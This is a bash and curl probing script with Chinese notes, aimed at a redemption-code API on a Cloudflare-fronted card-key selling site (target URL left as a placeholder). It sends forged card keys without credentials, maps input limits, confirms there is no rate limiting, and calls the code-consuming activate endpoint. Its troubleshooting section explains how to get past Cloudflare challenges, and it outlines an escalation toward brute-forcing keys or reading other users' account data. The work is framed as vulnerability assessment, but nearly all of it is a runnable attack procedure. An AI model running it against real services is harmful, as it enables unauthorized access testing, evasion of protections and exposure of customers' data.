# ============================================================
# 兑换凭证（card_key）校验面：零凭据可达 + 无频率控制 判定链路
# 靶标形态：自研代充/发卡站（Cloudflare 前置 + FastAPI 风格 JSON API）
#   POST /api/activate/preview  {card_key, session_text?}   # 预览，不消耗
#   POST /api/activate          {card_key, session_text, confirm_email:true, confirm_overwrite:false}  # 消耗
# 前置：零凭据（无 Cookie / 无订单 X-Order-Token / 无 Turnstile）；必须直连
# ============================================================

H='https://<target>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
POST() { curl -sS --noproxy '*' -X POST "$H/api/activate/preview" \
  -H 'Content-Type: application/json' -H 'Accept: application/json' \
  -H "Origin: $H" -H "Referer: $H/" -A "$UA" "$@"; }

# ---------- 1) 主判据：零凭据单发即驱动凭证库查询 ----------
POST --data-binary '{"card_key":"ABCDEFGH12345678"}' -D hdr.txt -o body.txt \
  -w 'HTTP=%{http_code} SIZE=%{size_download}\n'
cat body.txt
# 成立：400 + {"detail":"兑换凭证无效，请检查后重新输入"}（本例 52B）
# 关键对照：同码不带 session_text 与带 session_text("x"*40) 响应逐字节一致
#   ⇒ session_text 可选，凭证校验在会话解析之前执行（一枚自造 card_key 就能打到凭证库）

# ---------- 2) 服务端输入边界（二分长度 + 字符集） ----------
for n in 1 4 8 16 32 64 65 128; do
  python3 -c "import json;print(json.dumps({'card_key':'A'*$n}))" > /tmp/b.json
  printf 'n=%-4s ' "$n"
  POST --data-binary @/tmp/b.json -o /dev/null -w '%{http_code} %{size_download}\n'
  sleep 3
done
# 判据：n<=64 → 400/52B「兑换凭证无效」；n>=65 → 422/40B「会话资料格式不正确」
#   ⇒ 长度上限精确 64，无最小长度（n=1 也进业务层；客户端 8 字符下限只是按钮 disabled，非服务端）
# 字符集各 1 发（均 ≤64）：纯数字 / 小写+数字 / "ABCDE-FGHIJ-12345" / 中文 / 含空格 / <>'";/\|{}[]!@#$%^
#   → 全部 400/52B（无一条 422）⇒ 无字符集白名单或黑名单，任意字符均进业务层查询

# ---------- 3) 频控面（同出口 IP，串行 ≥3s，20 连发） ----------
for i in $(seq 1 20); do
  printf 'i=%-2s ' "$i"
  POST --data-binary "{\"card_key\":\"RATE-LIMIT-TEST-$i\"}" -D h$i.txt -o b$i.txt \
    -w 'HTTP=%{http_code} SIZE=%{size_download} TIME=%{time_total}\n'
  sleep 3.05
done
grep -iE 'retry-after|x-ratelimit|cf-mitigated' h*.txt
# 判据：全 400/52B；无 429；无 Retry-After；无 X-RateLimit-Limit/Remaining/Reset；无 cf-mitigated；
#       延迟无单调递增（本例 855–2153ms 抖动）
# 注意：偶发 SSL EOF ≠ 封禁。必须立刻 curl 单发复测；复测仍 400 则判为瞬时链路抖动

# ---------- 4) preview vs activate 的关系（分支差异） ----------
curl -sS --noproxy '*' -X POST "$H/api/activate" \
  -H 'Content-Type: application/json' -H "Origin: $H" -H "Referer: $H/" -A "$UA" \
  --data-binary '{"card_key":"ABCDE-FGHIJ-12345","session_text":"xxxxxxxxxxxxxxxxxxxxxxxxxxxx","confirm_email":true,"confirm_overwrite":false}' \
  -o act.txt -w 'HTTP=%{http_code} SIZE=%{size_download}\n'; cat act.txt
# 与 preview 同码响应逐字节一致 ⇒ 共用同一前置校验
# 差异只在成功分支：preview 不消耗 / activate 消耗并回 {order_no, view_token}（需有效码才能坐实）

# ---------- 5) 定性边界（务必别写成"可枚举/可爆破"） ----------
# 真实凭证为上游 15 位字母数字（前端 placeholder "XXXXX-XXXXX-XXXXX"，36^15≈2.2e23），
# 且前端无 card_key 输入框（由订单详情回填），格式不可预测 ⇒ 枚举物理不可行
# ⇒ 只记「控制缺口 / 有效性 oracle 面暴露」，定 low
# 升级触发条件：一旦从任意真实订单（card_key 字段，需 X-Order-Token 或后台会话）或
#   后台 /api/admin/supplier-cdks 取得 1 个真实码样本，格式即被反推，凭零频控可升 medium；
#   同时若 preview 成功分支回 email_masked/plan_type/expires_at/product_name/order_no 且跨订单可达，
#   则构成「兑换凭证 → 他人账号信息」读取 oracle，价值高于枚举本身

# ---------- 失败时的常见原因 ----------
# - 422「会话资料格式不正确」：card_key 超 64 或 body 结构不对（说明请求已到应用层，不是被 WAF 拦）
# - 403 / 挑战页 / cf-mitigated：命中 Cloudflare 挑战，换直连 + 浏览器 UA，别用默认 curl UA
# - 000 / TLS EOF：走了记录代理被改写，改 curl --noproxy '*' 或 requests trust_env=False
# - 429 / Retry-After：目标已加限速，本条"零频控"结论不成立
# - 404/405：端点已下线或方法变更，从主包 main.js 里 grep activatePreview / activate 重新取契约